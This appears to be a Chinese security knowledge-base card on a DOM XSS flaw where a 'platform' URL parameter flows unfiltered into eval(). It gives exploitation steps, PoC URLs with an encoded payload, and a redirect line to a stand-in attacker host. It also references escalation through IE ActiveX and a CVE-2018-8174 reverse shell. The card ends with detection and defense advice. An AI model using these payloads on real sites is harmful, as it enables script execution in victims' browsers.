---
id: web-generic-xss-dom-eval-getparam-location-search-param
title: DOM XSS：getParam 从 location.search 取 platform 参数原样返回，eval(platform) 直接执行，?platform=alert(1) 即触发
type: scenario
domain: web
path: web/generic/xss
technique: dom-xss-eval-getparam-location-search-param
tags:
- xss
- dom-xss
- eval
- location-search
- url-parameter
- javascript
- client-side
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1369
  verified_at: '2026-12-18T16:56:45+08:00'
  notes: 已对照原文全文与图片01-06核对：index.js 中 platform=getParam('platform'); if(platform!=null){opt.url=eval(platform);}，getParam 用 unescape(location.search).substring(1).split('&') 按参数取 split('=')[1] 无过滤返回（图01/02/03 显示 platform=alert("xss") 原样返回），进入 eval code 栈帧（图04）并弹出 xss（图05）均与原文一致；原文未写受影响版本，无 CVE；无真实单位名/作者名/宣传域名残留（仅原文占位 target）；dedup 仅自匹配，无同链他卡。未执行 PoC。
url: /docs/web/generic/xss/web-generic-xss-dom-eval-getparam-location-search-param/
draft: false
kb_aliases:
- eval(location.search 参数)
- getParam eval 注入
- platform 参数 DOM XSS
- opt.url eval XSS
- URL 参数直入 eval
---

## 一句话结论

页面 `index.js` 里 `platform = getParam('platform'); if (platform != null) { opt.url = eval(platform); }`：`getParam()` 把 `location.search` 中 `platform=` 后的值原样返回（`unescape` 后按 `&`/`=` 切分，无任何过滤），随后直接传入 `eval()` 执行，于是 `?platform=alert(1)` 甚至任意 JS/编码后的系统命令代码都会在当前页面域执行（DOM 型 XSS）。

## 原理

- **源（getParam）**：`arrSource = unescape(this.location.search).substring(1).split("&")`，遍历找到参数名等于 `platform`（大小写不敏感）的那项，`paramValue = arrSource[i].split("=")[1]` 原样返回值，未做任何转义/白名单。
- **汇（eval）**：调用方 `if (platform != null) { opt.url = eval(platform); }` 直接把用户可控字符串当 JS 表达式求值——`eval` 是代码执行汇，任何 URL 参数内容都会执行。
- **为什么是 DOM XSS**：整个过程只在浏览器端读取 `location.search`，参数不经服务端输出；服务端 WAF/输出编码看不到。`unescape()` 还会解码 `%xx`，便于传编码载荷。
- **限制**：`split("=")[1]` 只取第一个 `=` 后的部分，载荷中尽量避免 `=`（可用 `eval(String.fromCharCode(...))` 等）；只影响用同一 URL 访问的受害者在自身浏览器的当前域。
- **危害提升**：XSS 本身在浏览器沙箱内，要执行系统命令需借助 IE ActiveX（见关联卡）或浏览器漏洞 EXP（见关联卡）。

## 触发条件

- 页面 JS 把 URL 参数（`location.search` 经 getParam 等解析）直接传入 `eval`/`Function` 等代码执行汇，无过滤。
- 受害者访问带载荷的链接（反射/DOM）；无需登录态也可执行 JS，危害大小取决于页面域与受害者浏览器。

## 利用步骤

1. 定位 `index.js`：`platform = getParam('platform')` → `opt.url = eval(platform)`。
2. 构造 `?platform=alert(1)` 验证（原文在浏览器断点/控制台可见 `eval code` 栈帧、弹窗）。
3. 替换为任意 JS：如 `?platform=eval(String.fromCharCode(...))` 传编码后的代码，或直接 `?platform=location='http://attacker/exploit.html'` 等。
4. 视目标环境升级（IE ActiveX / 浏览器漏洞）。

## PoC

```text
http://target/?platform=alert(1)
http://target/?platform=eval(String.fromCharCode(97,108,101,114,116,40,49,41))
```

原文调试：`platform` 返回值即 URL 中的完整值（图：控制台显示 `platform = "alert(\"xss\")"`），堆栈显示进入 `eval code`。

## 变体与关联

- 同篇的升级路径：[[web-generic-xss-ie-activex-wscript-shell-command-execution]]（IE ActiveXObject WScript.Shell 执行命令，需允许未标记安全的 ActiveX）、[[web-generic-xss-dom-xss-cve-2018-8174-browser-exploit-rce-reverse-shell]]（加载 CVE-2018-8174 公开 EXP 打 IE 得反弹 shell）。
- 通用 DOM XSS 源汇基础见 [[web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks]]；eval(location.pathname) 场景见 [[web-generic-xss-eval-location-pathname-nginx-percent2f-js-syntax]]。
- 变体：`eval(platform)` 可换 `Function(platform)()`、`setTimeout(platform)`、`opt.url=` 的属性注入等；源可换 `location.hash`/`window.name`。

## 检测与防御

- 修复：不要把 URL 参数传入 `eval`；`opt.url` 用白名单枚举值或 URL 校验（协议/域白名单）。
- 检测：页面 JS 中出现 `eval(getParam(...))`、`eval(location.search...)` 模式；请求中 `platform=` 后跟 JS 语法。
- 加固：CSP 禁止 `unsafe-eval`；对 URL 参数做编码/白名单；浏览器侧禁用 ActiveX 并保持补丁更新。
